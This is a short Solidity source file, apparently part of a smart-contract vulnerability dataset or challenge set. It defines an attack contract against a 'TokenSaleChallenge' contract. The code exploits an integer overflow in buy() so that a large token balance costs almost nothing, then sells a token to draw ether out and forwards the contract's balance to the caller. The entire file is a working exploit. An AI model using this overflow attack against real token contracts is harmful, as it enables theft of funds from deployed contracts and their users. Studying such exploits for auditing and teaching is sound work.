pragma solidity ^0.4.24;
import "../dataset/arithmetic/tokensalechallenge.sol";

contract TokenSaleAttack {
    TokenSaleChallenge public target;

    function TokenSaleAttack(address _target) public {
        target = TokenSaleChallenge(_target);
    }

    // Exploit the integer overflow in buy(): choosing numTokens so that
    // numTokens * 1 ether overflows uint256 down to a tiny msg.value.
    function attack(uint256 numTokens) public payable {
        target.buy.value(msg.value)(numTokens);
        // We now hold a gigantic token balance; sell 1 token to pull 1 ether out.
        target.sell(1);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function () public payable {}
}
